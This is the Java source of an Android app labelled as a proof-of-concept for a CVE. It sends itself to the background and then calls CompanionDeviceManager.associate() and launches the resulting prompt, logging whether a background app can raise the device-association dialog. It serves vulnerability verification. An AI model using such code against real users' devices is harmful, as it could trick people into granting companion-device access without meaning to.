package poc.cve58837;

import android.app.Activity;
import android.app.ActivityManager;
import android.companion.AssociationInfo;
import android.companion.AssociationRequest;
import android.companion.CompanionDeviceManager;
import android.content.IntentSender;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

public final class MainActivity extends Activity {
    private static final String TAG = "CVE58837";
    private static final int REQUEST_ASSOCIATION = 54124;
    private static final long BACKGROUND_DELAY_MS = 5000;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private TextView status;
    private boolean scheduled;
    private boolean backgroundMode;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        backgroundMode = getIntent().getBooleanExtra("background", true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setPadding(48, 48, 48, 48);

        status = new TextView(this);
        status.setText("Ready. The test waits 5 seconds, then calls CompanionDeviceManager.associate().");
        status.setTextSize(18);
        root.addView(status, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));

        Button run = new Button(this);
        run.setText("Run background association test");
        run.setOnClickListener(v -> scheduleTest());
        LinearLayout.LayoutParams buttonParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        buttonParams.topMargin = 32;
        root.addView(run, buttonParams);

        setContentView(root);

        if (getIntent().getBooleanExtra("auto", false)) {
            handler.postDelayed(this::scheduleTest, 500);
        }
    }

    private void scheduleTest() {
        if (scheduled) {
            return;
        }
        scheduled = true;
        status.setText(backgroundMode
                ? "Scheduled. Moving to the background now."
                : "Scheduled. Keeping the app in the foreground.");
        Log.i(TAG, "TEST_SCHEDULED delayMs=" + BACKGROUND_DELAY_MS
                + " backgroundMode=" + backgroundMode);

        handler.postDelayed(this::triggerAssociation, BACKGROUND_DELAY_MS);
        if (backgroundMode) {
            handler.postDelayed(() -> {
                boolean moved = moveTaskToBack(true);
                Log.i(TAG, "MOVED_TO_BACKGROUND result=" + moved);
            }, 250);
        } else {
            Log.i(TAG, "FOREGROUND_CONTROL retained=true");
        }
    }

    private void triggerAssociation() {
        ActivityManager.RunningAppProcessInfo state =
                new ActivityManager.RunningAppProcessInfo();
        ActivityManager.getMyMemoryState(state);
        Log.i(TAG, "TRIGGER_ASSOCIATE importance=" + state.importance
                + " importanceReasonCode=" + state.importanceReasonCode);

        CompanionDeviceManager manager = getSystemService(CompanionDeviceManager.class);
        AssociationRequest request = new AssociationRequest.Builder()
                .setSingleDevice(false)
                .build();

        try {
            manager.associate(request, getMainExecutor(),
                    new CompanionDeviceManager.Callback() {
                        @Override
                        public void onAssociationPending(IntentSender intentSender) {
                            Log.i(TAG, "CALLBACK_PENDING received=true");
                            try {
                                startIntentSenderForResult(intentSender, REQUEST_ASSOCIATION,
                                        null, 0, 0, 0);
                                Log.i(TAG, "INTENT_SENDER_STARTED success=true");
                            } catch (IntentSender.SendIntentException | RuntimeException e) {
                                Log.e(TAG, "INTENT_SENDER_STARTED success=false", e);
                            }
                        }

                        @Override
                        public void onAssociationCreated(AssociationInfo associationInfo) {
                            Log.i(TAG, "ASSOCIATION_CREATED id=" + associationInfo.getId());
                        }

                        @Override
                        public void onFailure(CharSequence error) {
                            Log.e(TAG, "CALLBACK_FAILURE error=" + error);
                        }
                    });
            Log.i(TAG, "ASSOCIATE_CALL_RETURNED normally=true");
        } catch (SecurityException e) {
            Log.e(TAG, "ASSOCIATE_SECURITY_EXCEPTION message=" + e.getMessage(), e);
        } catch (RuntimeException e) {
            Log.e(TAG, "ASSOCIATE_RUNTIME_EXCEPTION", e);
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, android.content.Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        Log.i(TAG, "ACTIVITY_RESULT request=" + requestCode + " result=" + resultCode);
    }

    @Override
    protected void onDestroy() {
        handler.removeCallbacksAndMessages(null);
        super.onDestroy();
    }
}
